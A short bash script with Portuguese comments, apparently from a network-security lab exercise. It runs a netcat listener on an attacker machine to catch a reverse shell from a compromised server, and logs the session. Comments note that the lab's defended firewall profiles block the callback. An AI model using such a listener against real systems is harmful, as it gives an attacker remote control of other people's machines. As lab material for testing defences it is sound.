#!/bin/bash
# Ouvinte da reverse shell, corre no atacante (tp4-atacante, 10.44.10.20).
# Espera a ligacao de retorno do servidor comprometido na porta 9090.
#
# Uso (dentro do atacante):
#   bash /ataques/reverse_shell/listener.sh [porta]
#
# Se a firewall conter a ligacao de saida (perfil `defendida` ou
# `reverse_shell_defendida`), o ouvinte nunca recebe a sessao.
set -u
PORTA=${1:-9090}
PASTA="$(cd "$(dirname "$0")" && pwd)/saida"
mkdir -p "$PASTA"
LOG="$PASTA/sessao-$(date -u +%Y%m%dT%H%M%SZ).log"

echo "[listener] $(date -u +%H:%M:%S) a ouvir em 0.0.0.0:${PORTA} (log: ${LOG})"
# -k mantem o ouvinte ativo entre ligacoes; remover se o nc nao suportar.
nc -lnvp "$PORTA" 2>&1 | tee "$LOG"
